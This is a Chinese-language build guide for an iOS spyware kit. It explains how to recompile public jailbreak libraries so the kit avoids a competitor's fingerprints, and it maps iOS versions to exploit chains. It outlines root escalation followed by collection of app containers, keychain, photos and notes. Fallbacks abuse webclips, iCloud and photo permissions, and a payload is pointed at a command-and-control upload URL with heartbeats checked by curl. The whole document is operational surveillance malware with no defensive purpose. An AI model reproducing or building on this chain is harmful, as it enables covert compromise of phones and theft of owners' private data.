# BUILD_CHAIN —— 自己编译内核链（不用对端二进制）

对端包里那 6 个 dylib 是从公开项目拼的。我们照同样的拼法自己编译，避免带他们的指纹。

## 组件 → 上游项目

| 我们的文件 | 上游 | 作用 |
|---|---|---|
| `libchoma.dylib` | [alfiecg24/ChOma](https://github.com/alfiecg24/ChOma) | 代码签名 / trustcache / Mach-O 解析 |
| `libjailbreak.dylib` | [opa334/Dopamine](https://github.com/opa334/Dopamine) 的 `BaseBin/libjailbreak` | `jbclient_dopamine_get_root` 等整套提权 API |
| `libgrabkernel2.dylib` | Dopamine `BaseBin` 内 | 按 build 取 kernelcache |
| `libxpf.dylib` | Dopamine `BaseBin/libjailbreak/xpf` | 运行时 patchfinder（allproc/kernproc/gadget） |
| kfd 原语 | [felix-pb/kfd](https://github.com/felix-pb/kfd) | 内核读写（已被 Dopamine 集成） |

## 编译（macOS）

```bash
# 0) 环境
brew install ldid xz
export THEOS=$HOME/theos
git clone --recursive https://github.com/theos/theos.git $THEOS

# 1) 拉 Dopamine
git clone --recursive https://github.com/opa334/Dopamine.git
cd Dopamine

# 2) 编译 basebin（产出 libjailbreak / libchoma / xpf / grabkernel2）
cd BaseBin
make clean
make            # 产物在 BaseBin/_build 或 packages/

# 3) 找产物
find . -name "libjailbreak.dylib" -o -name "libchoma.dylib" \
       -o -name "libxpf.dylib" -o -name "libgrabkernel2.dylib"

# 4) 替换到我们的载荷
cp <产物> ~/molly-clone/payload/ios-kit/Frameworks/
```

## 版本窗口（决定"能不能做到一样"）

| iOS | 公开链 | 结论 |
|---|---|---|
| 15.0 – 16.6.1（A12–A15） | kfd / Dopamine 系，成熟 | **能全效果**：容器直读、钥匙串、DCIM |
| 16.7 – 17.x | 部分可用，视芯片 | 要单独验；大概率只能到"部分能力" |
| 18.x | 无公开链 | 只能用我们的降级链（iCloud / 授权 / 快捷指令） |
| 26 / 27.x | 无公开链（只有私货） | 同上；对端声称支持 = 他们买的是私有链 |

## 我们的代码怎么接

```
Chain.swift
  dlopen /var/jb/usr/lib/libjailbreak.dylib
       → 包内 @executable_path/Frameworks/libjailbreak.dylib
  dlsym jbclient_initialize_primitives / jbclient_dopamine_get_root / exec_cmd_root

PatchFinder.swift
  dlopen libgrabkernel2.dylib → grab_kernelcache_for_build_number("22H390")
  dlopen libxpf.dylib        → xpf_find_allproc / kernproc / br_x22_gadget / pacda_gadget

Router.swift
  L0 起链成功 → collectDeep（容器/钥匙串/DCIM/备忘录）
  L0 失败     → L1 webclip / L2 iCloud / L3 相册授权 / L4 PWA
```

## 验证（真机）

```bash
# 包内 flag 指向我们的 C2
python payload/ios-kit/flag_gen.py --url https://你的C2/api/upload --out payload/ios-kit/Resources/flag

# 装到设备后看心跳
curl -s https://你的C2/api/events | grep chain
# 期望: {"ok":true,"stage":"root","jbroot":"/var/jb"} 且 euid=0
```

起链失败时心跳里会是 `{"ok":false,"stage":"dlopen"|"root","log":[...]}`，
按 `log` 定位是库没加载、还是原语初始化失败、还是提权被拒。
